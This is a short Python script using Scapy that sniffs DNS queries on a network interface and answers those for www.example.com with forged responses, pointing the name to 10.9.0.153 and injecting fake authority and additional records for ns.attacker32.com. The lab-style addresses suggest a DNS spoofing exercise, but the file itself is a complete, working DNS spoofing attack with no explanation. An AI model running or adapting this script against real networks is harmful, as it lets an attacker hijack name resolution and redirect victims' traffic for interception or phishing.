#!/usr/bin/env python3
from scapy.all import *

# Define target domain and fake data
TARGET_DOMAIN = "www.example.com"
FAKE_IP = "10.9.0.153"  # Redirected IP address

# Function to spoof DNS response
def spoof_dns(pkt):
    if DNS in pkt and TARGET_DOMAIN in pkt[DNS].qd.qname.decode('utf-8'):
        print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

        # Create spoofed DNS response
        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)  # Swap src and dst IPs
        udp = UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)  # Swap UDP ports
        anssec = DNSRR(rrname=pkt[DNS].qd.qname, ttl=300, rdata=FAKE_IP)  # Fake answer
        authsec = DNSRR(rrname="example.com", ttl=300, rdata="ns.attacker32.com")  # Fake authority
        addsec = DNSRR(rrname="ns.attacker32.com", ttl=300, rdata="10.9.0.153")  # Fake additional record
        dns = DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd, an=anssec, ns=authsec, ar=addsec)
        spoofpkt = ip / udp / dns  # Assemble packet

        # Send the spoofed packet
        send(spoofpkt, verbose=0)
        print(f"Sent spoofed DNS response for {TARGET_DOMAIN} with fake IP: {FAKE_IP}")

# Sniff DNS packets
myFilter = "udp port 53"  # Filter for DNS packets
pkt = sniff(iface="br-b7f314cda2c9", filter=myFilter, prn=spoof_dns)
